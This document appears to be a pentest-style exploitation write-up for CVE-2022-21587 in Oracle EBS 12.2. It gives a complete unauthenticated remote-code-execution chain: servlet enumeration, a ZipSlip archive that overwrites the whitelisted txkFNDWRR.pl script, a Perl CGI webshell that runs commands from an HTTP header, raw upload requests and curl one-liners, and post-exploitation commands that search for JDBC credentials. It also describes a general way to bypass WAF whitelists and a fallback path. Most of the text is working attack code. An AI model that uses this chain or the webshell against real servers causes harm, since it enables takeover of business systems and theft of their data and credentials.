# ZipSlip via Uuencoded Upload with WAF Whitelist Bypass to Unauthenticated RCE (CVE-2022-21587)

## Overview

Oracle EBS 12.2's `BneUploaderService` servlet accepts uuencoded file uploads that are decoded and unzipped without path traversal sanitization → classic ZipSlip arbitrary file write. `WLFilter` URL whitelist blocks requests to newly written files — including JSP webshells written to webroot. Bypass: overwrite existing Perl CGI script (`txkFNDWRR.pl`) already in whitelist, executed via `weblogic.servlet.CGIServlet` for any `.pl` request → unauthenticated RCE (P1, CVSS 9.8) without valid credentials.

## Indicators of Vulnerability

- Oracle EBS 12.2 before October 2022 Critical Patch Update
- `/OA_HTML/BneUploaderService` externally accessible without authentication
- Any of five `Bne*` WEBADI servlet paths responding to unauthenticated requests
- OHS running on port 8000 forwarding `.pl` requests to OACORE's CGI servlet
- `WLFilter` active (standard in EBS 12.2.7+)
- `weblogic.servlet.CGIServlet` handles `.pl` extensions

## Exploitation Methodology

### Step 1: Enumerate Vulnerable Servlet Paths

```bash
curl -sk https://target.example.com:8000/OA_HTML/BneUploaderService
curl -sk https://target.example.com:8000/OA_HTML/BneViewerXMLService
curl -sk https://target.example.com:8000/OA_HTML/BneDownloadService
curl -sk https://target.example.com:8000/OA_HTML/BneOfflineLOVService
# Non-401/403 response confirms servlet accessible unauthenticated
```

### Step 2: Understand Upload Code Path

```
# Pseudocode — doUploadFile branching:
if filename contains "uue":          ← triggered by bne:uueupload=true
    content = uudecode(raw_bytes)
    doUnZip(content)                 ← no path sanitization
else:
    write file directly

# doUnZip writes zip entry paths verbatim — ../  not stripped
```

`bne:uueupload=true` multipart field causes servlet to append `.uue` to upload filename, triggering uudecode branch.

### Step 3: Why JSP Webshells Fail (WLFilter)

```
# WLFilter allows only URLs in DB whitelist
# New file → not in whitelist → blocked
# Overwriting existing whitelisted JSP → compilation cache prevents reload
# Only overwriting existing whitelisted file that re-executes dynamically works
# 
# CGI bypass: txkFNDWRR.pl is pre-existing, already in whitelist
# Any *.pl request hits CGIServlet → re-executes script on every request (no cache)
```

### Step 4: Craft Perl CGI Webshell

```perl
use CGI;
print CGI::header( -type => 'text/plain' );
my $cmd = CGI::http('HTTP_CMD');
print system($cmd);
exit 0;
```

Save as `webshell.pl`.

### Step 5: Build Malicious Zip with Path Traversal

```bash
python3 slipit.py malicious.zip webshell.pl \
  --prefix "../../../u01/install/APPS/fs1/FMW_Home/webtier/instances/EBS_web_OHS1/config/OHS/EBS_web/cgi-bin/"
```

### Step 6: Uuencode Zip

```bash
apt install sharutils
uuencode malicious.zip malicious.zip > payload.uue
```

### Step 7: Upload via BneUploaderService

```http
POST /OA_HTML/BneUploaderService HTTP/1.1
Host: target.example.com:8000
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="bne:uueupload"

true
------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="upload.uue"
Content-Type: application/octet-stream

[uuencoded zip content]
------WebKitFormBoundary--
```

### Step 8: Execute Commands via Webshell

```http
GET /OA_HTML/txkFNDWRR.pl HTTP/1.1
Host: target.example.com:8000
CMD: id
```

Response: `uid=500(applmgr) gid=500(applmgr) groups=500(applmgr)`

## Validation and Impact Demonstration

### CONFIRM — Verify Arbitrary File Write

```bash
echo "ZipSlip PoC" > test.txt
python3 slipit.py test.zip test.txt --prefix "../../../../../../tmp/zipslip-test-"
uuencode test.zip test.zip > test.uue
# Upload via BneUploaderService, verify write via separate read path
```

### EXPLOIT — Full sequence

```bash
# 1. Upload
curl -sk -X POST https://target.example.com:8000/OA_HTML/BneUploaderService \
 -F "bne:uueupload=true" \
 -F "file=@payload.uue;filename=upload.uue"

# 2. Execute
curl -sk https://target.example.com:8000/OA_HTML/txkFNDWRR.pl -H "CMD: id"
# uid=500(applmgr)
```

### POC — Demonstrate RCE depth

```bash
curl -sk https://target.example.com:8000/OA_HTML/txkFNDWRR.pl \
 -H "CMD: grep -r 'jdbc' /u01/install/APPS/fs1 --include='*.xml' -l"
curl -sk https://target.example.com:8000/OA_HTML/txkFNDWRR.pl -H "CMD: ps aux"
# Restore original txkFNDWRR.pl after PoC to minimize operational impact
```

## Key Takeaways

- **Why**: `doUnZip` writes zip entry paths verbatim (CWE-22); uuencode branch provides non-obvious upload path bypassing WAF rules targeting standard zip uploads.
- **Content-type transformation hides zip**: uuencode→unzip pipeline hides zip from perimeter WAF.
- **WLFilter whitelist bypass generalizes**: Whenever security filter blocks new file access by URL whitelist, bypass class = "overwrite existing whitelisted file whose handler re-executes content on each request." CGI scripts and SSI templates prime candidates; compiled assets w/ caching poor candidates.
- **Severity**: P1 — unauthenticated RCE as application service account w/ direct access to EBS data estate.
- **Fallback**: If `txkFNDWRR.pl` patched or CGI path differs, FORMS WebLogic server webroot may accept JSP webshells through its own URL namespace w/o WLFilter coverage.
